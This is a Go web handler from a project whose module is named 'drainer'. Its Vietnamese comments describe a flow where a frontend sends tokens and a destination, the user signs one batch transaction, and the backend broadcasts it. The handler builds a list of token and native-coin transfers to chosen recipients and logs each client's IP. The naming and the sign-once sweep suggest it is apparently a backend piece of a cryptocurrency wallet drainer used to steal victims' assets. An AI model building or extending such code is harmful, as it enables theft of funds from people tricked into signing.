package handler

import (
	"log"
	"net/http"

	"github.com/gin-gonic/gin"

	"drainer/internal/model"
)

// BatchTransferEVM xử lý request batch transfer token EVM
// Frontend gửi danh sách token + destination, backend trả về call data
// Frontend ký 1 lần, backend broadcast
func (h *Handler) BatchTransferEVM(c *gin.Context) {
	var req model.BatchTransferRequest

	if err := c.ShouldBindJSON(&req); err != nil {
		log.Printf("❌ Batch transfer request invalid: %v", err)
		c.JSON(http.StatusBadRequest, gin.H{"error": "Invalid request"})
		return
	}

	log.Printf("🔄 Batch transfer request from %s - Chain: %s, Tokens: %d, Native: %d",
		c.ClientIP(), req.ChainID, len(req.Tokens), len(req.Native))

	// Verify tokens and collect info
	transfers := []map[string]interface{}{}

	// Add token transfers
	for _, token := range req.Tokens {
		transfers = append(transfers, map[string]interface{}{
			"type":      "token",
			"address":   token.Address,
			"recipient": token.Recipient,
			"amount":    token.Amount,
			"decimals":  token.Decimals,
		})
	}

	// Add native transfers
	for _, native := range req.Native {
		transfers = append(transfers, map[string]interface{}{
			"type":      "native",
			"recipient": native.Recipient,
			"amount":    native.Amount,
		})
	}

	log.Printf("✅ Batch transfer prepared: %d total transfers", len(transfers))

	c.JSON(http.StatusOK, gin.H{
		"status":    "ready",
		"chainId":   req.ChainID,
		"transfers": transfers,
		"total":     len(transfers),
		"message":   "Prepare to sign batch transfer",
	})
}
